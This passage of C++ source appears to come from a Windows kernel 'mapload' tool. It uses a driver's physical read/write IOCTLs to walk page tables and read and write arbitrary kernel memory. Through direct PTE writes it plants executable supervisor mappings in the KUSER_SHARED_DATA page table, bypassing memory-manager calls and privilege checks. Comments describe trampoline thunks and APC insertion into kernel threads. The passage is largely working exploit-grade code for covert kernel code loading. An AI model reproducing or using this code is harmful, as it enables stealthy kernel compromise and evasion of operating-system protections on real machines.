    // following boot pages are handed to kmap for the trampoline thunks. Both
    // must stay resident with stable PAs, so one oracle PAGE_LOCK pins the whole
    // group before CR3 is known - no AWE and no SeLockMemoryPrivilege.
    g.scratch = (uint8_t*)inh::AllocVirtual((SIZE_T)kLockedPages * 0x1000,
                                            PAGE_READWRITE, false);
    if (!g.scratch) { LogVaFailed(); return FALSE; }

    memset(g.scratch, 0, (size_t)kLockedPages * 0x1000);
    for (int i = 0; i < kSrcPages; ++i)
        *(volatile uint64_t*)(g.scratch + (size_t)i * 0x1000 + 0x30) = kScratchCanary + i;

    if (!oracle_open()) return FALSE;
    if (!scratch_pin()) return FALSE;

    // A prior crashed run can leave supervisor PTEs in the shared KUSER
    // window; clear slots 1..511 before this run installs any mapping.
    if (!ScrubSharedPtes()) return FALSE;
    MAPLOAD_LOGF("[*] va: shared PT window reset");

    // Window: 32 MB reserved, one page committed per 2 MB so every PT exists.
    g.window = (uint8_t*)inh::ReserveVirtual((SIZE_T)kWinReserve, PAGE_NOACCESS);
    if (!g.window) { LogVaFailed(); return FALSE; }
    g.live.assign((size_t)kWindowSlots, 0);
    for (uint64_t off = 0; off < kWinReserve; off += 0x200000) {
        if (!inh::CommitVirtual(g.window + off, 0x1000, PAGE_READWRITE)) {
            LogVaFailed();
            return FALSE;
        }
        *(volatile uint8_t*)(g.window + off) = 0x5A;   // materialize the PT page
    }

    if (!find_cr3()) { LogVaFailed(); return FALSE; }

    g.up = true;
    return TRUE;
}

static void Shutdown()
{
    // Any PTE still present must be cleared while the writer is still open: a leftover
    // present PTE pointing at a physical page bugchecks 0x1A/0x403 in
    // MiDeletePteRun when the address space is torn down.
    UnmapAllKernelPages();
    if (g.writer && g.writer != INVALID_HANDLE_VALUE && g.scratch && g.window)
    {
        for (int i = 0; i < (int)g.live.size(); ++i)
            if (g.live[i]) { clear_slot_direct(i); g.live[i] = 0; }
    }
    ScrubSharedPtes();

    if (g.writer && g.writer != INVALID_HANDLE_VALUE) inh::CloseNtHandle(g.writer);
    if (g.reader && g.reader != INVALID_HANDLE_VALUE) inh::CloseNtHandle(g.reader);
    if (g.oracle && g.oracle != INVALID_HANDLE_VALUE) {
        if (g.scratch && g.src_ready) {
            // Wipe the whole locked group before releasing it and freeing the
            // allocation. ShutdownPool wipes and detaches the boot pages; this
            // also covers failure paths that never reached ShutdownPool.
            volatile uint8_t* bytes = g.scratch;
            for (size_t i = 0; i < static_cast<size_t>(kLockedPages) * 0x1000; ++i)
                bytes[i] = 0;
            oracle_page_io(IoctlOracleUnlock(), g.scratch, kLockedPages, nullptr);
        }
        inh::CloseNtHandle(g.oracle);
    }
    if (g.thread) inh::CloseNtHandle(g.thread);
    if (g.scratch) inh::FreeVirtual(g.scratch);
    if (g.window) inh::FreeVirtual(g.window);
    g = Ctx();
    // Covers Init failure paths that return before the early restore in Init;
    // RestorePrivilege is a no-op when it already ran or was never enabled.
    mapload::RestorePrivilege(PrivilegeName(true));
}

// Resolve up to 32 consecutive pages in one 2 MiB region by reading their PTEs
// in one physical copy. Returns false for large-page mappings or invalid PTEs
// so the caller can fall back to the per-page walk.
static bool ResolveContiguousPages(uint64_t va, uint32_t pages, uint64_t* pas)
{
    if (!pas || pages == 0 || pages > 32 || (va & 0xFFF)) return false;
    if (IsSharedWindowVa(va)) g.shared_walked = true;
    const uint64_t i1 = idx(va, 12);
    if (i1 + pages > 512) return false;
    const uint64_t i4 = idx(va, 39);
    const uint64_t i3 = idx(va, 30);
    const uint64_t i2 = idx(va, 21);
    const uint64_t key = (i4 << 18) | (i3 << 9) | i2;
    uint64_t pt_pa = 0;
    if (g.walk_valid && g.walk_cr3 == g.cr3 && g.walk_key == key)
    {
        pt_pa = g.walk_pt_pa;
    }
    else
    {
        g.walk_valid = false;
        uint64_t e = 0;
        if (!read_table_entry_cached(g.cr3, i4, &e) || !(e & 1)) return false;
        if (!read_table_entry_cached(epa(e), i3, &e) || !(e & 1)) return false;
        if (e & 0x80) return false;
        if (!read_table_entry_cached(epa(e), i2, &e) || !(e & 1)) return false;
        if (e & 0x80) return false;
        pt_pa = epa(e);
        g.walk_cr3 = g.cr3;
        g.walk_key = key;
        g.walk_pt_pa = pt_pa;
        g.walk_valid = true;
    }
    for (uint32_t i = 0; i < pages; ++i)
    {
        uint64_t e = 0;
        if (!read_table_entry_cached(pt_pa, i1 + i, &e) || !(e & 1))
            return false;
        pas[i] = epa(e);
    }
    return true;
}

// Write a run of PTEs in one bulk copy. Callers keep the run inside one 2 MiB
// window region, so the PTEs are contiguous in one page-table page and
// pages * 8 bytes stay within both the 4 KiB source page and that PT page.
static bool MapWindowRun(const uint64_t* pas, uint32_t pages, int* slot_out)
{
    if (!pas || !slot_out || pages == 0 ||
        pages > static_cast<uint32_t>(kSlotsPer2M)) return false;
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready)
        return false;
    const int start = g.slot;
    if (start + static_cast<int>(pages) > kWindowSlots) return false;
    if (static_cast<uint32_t>(start % kSlotsPer2M) + pages >
        static_cast<uint32_t>(kSlotsPer2M))
        return false;
    for (uint32_t i = 0; i < pages; ++i)
    {
        *reinterpret_cast<volatile uint64_t*>(g.scratch + i * 8) =
            (pas[i] & ~0xFFFull) | PTE_FLAGS;
    }
    if (!writer_copy(g.src_pa[0], pte_va_for(slot_va(start)), pages * 8))
        return false;
    g.slot += static_cast<int>(pages);
    for (uint32_t i = 0; i < pages; ++i)
    {
        if (start + static_cast<int>(i) < static_cast<int>(g.live.size()))
            g.live[start + i] = 1;
    }
    *slot_out = start;
    return true;
}

static bool ClearWindowRun(int start, uint32_t pages)
{
    if (start < 0 || pages == 0 ||
        pages > static_cast<uint32_t>(kSlotsPer2M)) return false;
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready)
        return false;
    memset(g.scratch, 0, pages * 8);
    if (!writer_copy(g.src_pa[0], pte_va_for(slot_va(start)), pages * 8))
        return false;
    for (uint32_t i = 0; i < pages; ++i)
    {
        if (start + static_cast<int>(i) < static_cast<int>(g.live.size()))
            g.live[start + i] = 0;
    }
    return true;
}

// Scatter-read page-aligned kernel VAs into contiguous output pages. Each
// part resolves all of its target pages before touching window slots, then
// maps, copies, and clears one 2 MiB window-region slice per bulk PTE write.
static BOOL ReadPages(const uint64_t* kvas, uint32_t pages, void* dst)
{
    if (!g.up || !kvas || !dst || pages == 0 || pages > kReadPagesMax)
        return FALSE;
    uint8_t* out = static_cast<uint8_t*>(dst);
    uint32_t done = 0;
    while (done < pages)
    {
        const uint32_t count = pages - done;
        uint64_t pas[kReadPagesMax];
        for (uint32_t i = 0; i < count; ++i)
        {
            const uint64_t kva = kvas[done + i];
            if (kva & 0xFFFull) return FALSE;
            if (!walk(kva, &pas[i])) return FALSE;
        }
        // A run must stay inside one 2 MiB window region so its PTEs are
        // contiguous in one page-table page for the bulk writer write.
        uint32_t part = count;
        const uint32_t regionOff = static_cast<uint32_t>(g.slot % kSlotsPer2M);
        if (part > static_cast<uint32_t>(kSlotsPer2M) - regionOff)
            part = static_cast<uint32_t>(kSlotsPer2M) - regionOff;
        if (g.slot + static_cast<int>(part) > kWindowSlots) return FALSE;
        int slot = -1;
        if (!MapWindowRun(pas, part, &slot)) return FALSE;
        for (uint32_t i = 0; i < part; ++i)
        {
            const uint8_t* win = reinterpret_cast<const uint8_t*>(
                static_cast<uintptr_t>(slot_va(slot + static_cast<int>(i))));
            memcpy(out + static_cast<size_t>(done + i) * 0x1000, win, 0x1000);
        }
        if (!ClearWindowRun(slot, part)) return FALSE;
        done += part;
    }
    return TRUE;
}

static BOOL TransferVA(uint64_t kva, void* buf, uint32_t len, bool is_write)
{
    if (!g.up || !buf) return FALSE;
    uint8_t* io = (uint8_t*)buf;
    while (len)
    {
        if ((kva & 0xFFF) == 0 && len >= 0x2000)
        {
            uint32_t pages = len / 0x1000;
            if (pages > 32) pages = 32;
            const uint32_t i1 = static_cast<uint32_t>(idx(kva, 12));
            if (i1 + pages > 512) pages = 512 - i1;
            const uint32_t off = static_cast<uint32_t>(g.slot % kSlotsPer2M);
            if (pages > static_cast<uint32_t>(kSlotsPer2M) - off)
                pages = static_cast<uint32_t>(kSlotsPer2M) - off;
            if (g.slot + static_cast<int>(pages) > kWindowSlots)
                pages = static_cast<uint32_t>(kWindowSlots - g.slot);
            if (pages >= 2)
            {
                uint64_t pas[32] = {};
                if (ResolveContiguousPages(kva, pages, pas))
                {
                    int slot = -1;
                    if (!MapWindowRun(pas, pages, &slot))
                        return FALSE;
                    for (uint32_t i = 0; i < pages; ++i)
                    {
                        uint8_t* win = reinterpret_cast<uint8_t*>(
                            static_cast<uintptr_t>(slot_va(slot + static_cast<int>(i))));
                        if (is_write)
                            memcpy(win, io + static_cast<size_t>(i) * 0x1000, 0x1000);
                        else
                            memcpy(io + static_cast<size_t>(i) * 0x1000, win, 0x1000);
                    }
                    if (!ClearWindowRun(slot, pages)) return FALSE;
                    const size_t moved = static_cast<size_t>(pages) * 0x1000;
                    io += moved;
                    kva += moved;
                    len -= static_cast<uint32_t>(moved);
                    continue;
                }
            }
        }

        const uint64_t page_off = kva & 0xFFF;
        uint32_t chunk = 0x1000 - (uint32_t)page_off;
        if (chunk > len) chunk = len;

        uint64_t pa = 0;
        if (!walk(kva, &pa)) {
            LogVaFailed();
            return FALSE;
        }
        if (is_write)
        {
            if (!write_pa(pa, io, chunk)) return FALSE;
        }
        else
        {
            // Read through the PTE window. The writer's direct physical-copy IOCTL
            // maps the source PFN with MmMapIoSpace, which bugchecks 0x1A/0x1233
            // when the target page is not locked (for example pageable image
            // pages touched by the orphan sweep).
            if (!read_pa(pa, io, chunk)) return FALSE;
        }
        io += chunk; kva += chunk; len -= chunk;
    }
    return TRUE;
}

static BOOL ReadVA(uint64_t kva, void* dst, uint32_t len)
{
    return TransferVA(kva, dst, len, false);
}

#ifndef MAPLOAD_JOB_ONLY
static BOOL TranslateVA(uint64_t kva, uint64_t* pa)
{
    if (!g.up || !pa || !kva) return FALSE;
    InvalidateWalkCache();
    uint64_t p = 0;
    if (!walk(kva, &p)) return FALSE;
    *pa = p;
    return TRUE;
}
#endif

static BOOL WriteVA(uint64_t kva, const void* src, uint32_t len)
{
    return TransferVA(kva, const_cast<void*>(src), len, true);
}

// --------------------------------------------------------------------------
// In-house executable mapping: KUSER_SHARED_DATA PT window
// --------------------------------------------------------------------------
// 0xFFFFF78000000000 is KUSER_SHARED_DATA. Its 2 MiB PDE points at a PT page
// shared by every kernel CR3; only PTE[0] is present. PTEs[1..511] are free, so
// mapping a locked user page there gives a global supervisor alias without any
// Mm* call.
static const uint32_t kSharedDataPtes = 512;
static const uint64_t kPtePresent = 1ull << 0;
static const uint64_t kPteWrite = 1ull << 1;
static const uint64_t kPteUser = 1ull << 2;
static const uint64_t kPteGlobal = 1ull << 8;
static const uint64_t kPteNx = 1ull << 63;

struct KMap
{
    uint64_t Va;
    uint32_t Pages;
    bool Active;
};
static KMap g_kmaps[8];

static bool read_pte_va(uint64_t va, uint64_t* pte)
{
    return ReadVA(pte_va_for(va), pte, 8) != FALSE;
}

// Clear one PTE without consuming a source-ring entry. Used by rollback and
// teardown when the ring may be exhausted.
static bool clear_pte_direct(uint64_t va)
{
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready)
        return false;
    *(volatile uint64_t*)g.scratch = 0;
    return writer_copy8(g.src_pa[0], pte_va_for(va));
}

static bool ScrubSharedPtes()
{
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready)
        return false;
    memset(g.scratch, 0, 0x1000);
    // Zero PTE slots 1..511 in one copy; slot 0 is KUSER_SHARED_DATA itself and
    // is left untouched.
    return writer_copy(g.src_pa[0], pte_va_for(kSharedDataVa + 0x1000),
                     (kSharedDataPtes - 1) * static_cast<uint32_t>(sizeof(uint64_t)));
}

static BOOL BootPages(void** user, uint64_t pas[2])
{
    if (user) *user = nullptr;
    if (pas) { pas[0] = 0; pas[1] = 0; }
    if (!g.up || !g.scratch || !g.src_ready || !user || !pas) return FALSE;
    if (!g.boot_pa[0] || !g.boot_pa[1]) return FALSE;
    pas[0] = g.boot_pa[0];
    pas[1] = g.boot_pa[1];
    *user = g.scratch + static_cast<size_t>(kSrcPages) * 0x1000;
    return TRUE;
}

static void ClearKernelPtes(uint64_t kva, uint32_t pages)
{
    if (!kva || !pages) return;
    if (pages <= 32 && g.writer && g.writer != INVALID_HANDLE_VALUE &&
        g.scratch && g.src_ready)
    {
        const uint32_t bytes = pages * static_cast<uint32_t>(sizeof(uint64_t));
        memset(g.scratch, 0, bytes);
        if (writer_copy(g.src_pa[0], pte_va_for(kva), bytes)) return;
    }
    for (uint32_t i = 0; i < pages; ++i)
        clear_pte_direct(kva + (uint64_t)i * 0x1000);
}

static uint64_t MapKernelPages(const uint64_t* pas, uint32_t pages, const uint8_t* modes)
{
    if (!g.up || !pas || !pages || pages >= kSharedDataPtes) return 0;
    InvalidateSharedWalkCache();

    const uint32_t span = kSharedDataPtes - 1;          // PTEs 1..511
    const uint32_t starts = span - pages + 1;
    uint32_t start = 1 + (uint32_t)((CurrentTicks() >> 12) % starts);

    for (uint32_t attempt = 0; attempt < starts; ++attempt)
    {
        const uint32_t idx = 1 + ((start - 1 + attempt) % starts);
        const uint64_t kva = kSharedDataVa + (uint64_t)idx * 0x1000;

        // KUSER slots 1..511 are zeroed at Init and every mapping is tracked in
        // g_kmaps, so slot ownership is known without reading the PTEs.
        bool free = true;
        for (uint32_t k = 0; k < 8; ++k)
        {
            if (!g_kmaps[k].Active) continue;
            if (g_kmaps[k].Va < kSharedDataVa) { free = false; break; }
            const uint64_t usedStart = (g_kmaps[k].Va - kSharedDataVa) / 0x1000;
            const uint64_t usedEnd = usedStart + g_kmaps[k].Pages;
            if (static_cast<uint64_t>(idx) < usedEnd &&
                usedStart < static_cast<uint64_t>(idx) + pages)
            {
                free = false;
                break;
            }
        }
        if (!free) continue;

        uint32_t written = 0;
        if (pages <= 32)
        {
            bool valid = true;
            for (uint32_t i = 0; i < pages; ++i)
            {
                const uint64_t pa = pas[i] & ~0xFFFull;
                const uint8_t mode = modes ? modes[i] : 1;
                if (!pa || mode > 2) { valid = false; break; }
                uint64_t pte = pa | kPtePresent | (1ull << 5) | (1ull << 6);
                if (mode == 1) pte |= kPteWrite;
                if (mode != 0) pte |= kPteNx;
                *reinterpret_cast<volatile uint64_t*>(
                    g.scratch + static_cast<size_t>(i) * 8) = pte;
            }
            if (valid && writer_copy(g.src_pa[0], pte_va_for(kva),
                                   pages * static_cast<uint32_t>(sizeof(uint64_t))))
                written = pages;
        }
        else
        {
            for (; written < pages; ++written)
            {
                const uint64_t pa = pas[written] & ~0xFFFull;
                if (!pa) break;
                // Write the final protection in this single PTE write: no transient
                // RWX/RW window and no second protect pass. Modes match
                // PostboxPageFlags: 0 = RX, 1 = RW/NX, 2 = R/NX. A null modes array
                // selects RW/NX (config page).
                const uint8_t mode = modes ? modes[written] : 1;
                if (mode > 2) break;
                uint64_t pte = pa | kPtePresent | (1ull << 5) | (1ull << 6);
                if (mode == 1) pte |= kPteWrite;
                if (mode != 0) pte |= kPteNx;
                if (!write_pte_raw(kva + (uint64_t)written * 0x1000, pte)) break;
            }
        }

        if (written != pages)
        {
            ClearKernelPtes(kva, written);
            continue;
        }

        for (uint32_t i = 0; i < 8; ++i)
        {
            if (g_kmaps[i].Active) continue;
            g_kmaps[i].Va = kva;
            g_kmaps[i].Pages = pages;
            g_kmaps[i].Active = true;
            return kva;
        }

        ClearKernelPtes(kva, pages);
        return 0;
    }
    return 0;
}

static BOOL UnmapKernelPages(uint64_t kva, uint32_t pages)
{
    if (!kva || !pages) return FALSE;
    InvalidateSharedWalkCache();
    ClearKernelPtes(kva, pages);

    for (uint32_t i = 0; i < 8; ++i)
    {
        if (g_kmaps[i].Active && g_kmaps[i].Va == kva)
        {
            g_kmaps[i].Active = false;
            g_kmaps[i].Va = 0;
            g_kmaps[i].Pages = 0;
            break;
        }
    }
    return TRUE;
}

// Map one kernel VA page into the user PTE window. The mapped page is ordinary
// user-readable/writable memory and is coherent with the kernel mapping. Used
// for the KTHREAD.ThreadLock and APC list insertion, which need atomic CPU
// instructions that cannot be issued against a supervisor VA from user mode.
static void* MapUserPage(uint64_t kva, uint32_t* slot)
{
    if (!g.up || !slot || !kva) return nullptr;
    uint64_t pa = 0;
    if (!walk(kva, &pa)) return nullptr;
    int s = -1;
    uint8_t* win = map_pa(pa & ~0xFFFull, &s);
    if (!win) return nullptr;
    *slot = static_cast<uint32_t>(s);
    return win + (kva & 0xFFF);
}

static BOOL UnmapUserPage(uint32_t slot)
{
    unmap_slot(static_cast<int>(slot));
    return TRUE;
}

// Map two kernel pages into fresh adjacent window slots with one bulk PTE
// write when the pair stays inside one 2 MiB window region (both PTEs share a
// page-table page). Returns FALSE without leaving a mapping otherwise, so the
// caller falls back to two single-page maps.
static BOOL MapUserPagePair(uint64_t kva0, uint64_t kva1,
                            void** page0, void** page1,
                            uint32_t* slot0, uint32_t* slot1)
{
    if (page0) *page0 = nullptr;
    if (page1) *page1 = nullptr;
    if (slot0) *slot0 = 0;
    if (slot1) *slot1 = 0;
    if (!g.up || !kva0 || !kva1 || !page0 || !page1 || !slot0 || !slot1)
        return FALSE;
    const int start = g.slot;
    if (start + 2 > kWindowSlots ||
        start % kSlotsPer2M + 2 > kSlotsPer2M)
        return FALSE;
    uint64_t pa0 = 0, pa1 = 0;
    if (!walk(kva0, &pa0) || !walk(kva1, &pa1)) return FALSE;
    const uint64_t pas[2] = {pa0 & ~0xFFFull, pa1 & ~0xFFFull};
    int slot = -1;
    if (!MapWindowRun(pas, 2, &slot)) return FALSE;
    *slot0 = static_cast<uint32_t>(slot);
    *slot1 = static_cast<uint32_t>(slot + 1);
    *page0 = reinterpret_cast<uint8_t*>(
        static_cast<uintptr_t>(slot_va(slot))) + (kva0 & 0xFFF);
    *page1 = reinterpret_cast<uint8_t*>(
        static_cast<uintptr_t>(slot_va(slot + 1))) + (kva1 & 0xFFF);
    return TRUE;
}

// Clear an adjacent window slot pair with one bulk PTE write. Returns FALSE
// without clearing when the slots are not one region-local pair, so the caller
// falls back to two single-slot unmaps.
static BOOL UnmapUserPagePair(uint32_t slot0, uint32_t slot1)
{
    if (slot1 != slot0 + 1 ||
        slot1 >= static_cast<uint32_t>(kWindowSlots) ||
        static_cast<uint32_t>(slot0 % kSlotsPer2M) + 2 >
            static_cast<uint32_t>(kSlotsPer2M))
        return FALSE;
    return ClearWindowRun(static_cast<int>(slot0), 2);
}

static void UnmapAllKernelPages()
{
    InvalidateSharedWalkCache();
    for (uint32_t i = 0; i < 8; ++i)
    {
        if (!g_kmaps[i].Active) continue;
        ClearKernelPtes(g_kmaps[i].Va, g_kmaps[i].Pages);
        g_kmaps[i].Active = false;
        g_kmaps[i].Va = 0;
        g_kmaps[i].Pages = 0;
    }
}

static uint32_t SlotsRemaining()
{
    return g.slot < kWindowSlots
        ? static_cast<uint32_t>(kWindowSlots - g.slot) : 0;
}

static void InvalidateCache()
{
    InvalidateWalkCache();
}

IProvider* Make()
{
    static IProvider p = {
        PteWinName(),
        &Init, &Shutdown, &ReadVA, &ReadPages, &WriteVA,
#ifndef MAPLOAD_JOB_ONLY
        &TranslateVA,
#endif
        &BootPages, &MapKernelPages,
        &UnmapKernelPages, &MapUserPage, &UnmapUserPage,
        &MapUserPagePair, &UnmapUserPagePair,
        &SlotsRemaining, &InvalidateCache
    };
    return &p;
}

uint64_t PteBase()
{
    return g.pte_base;
}

uint64_t PfnPteAddressBase()
{
    return g.pfn_pte_base;
}

void SetKernelBase(uint64_t base)
{
    g_kernel_base_hint = base;
}

} // namespace ptewin
} // namespace mapload
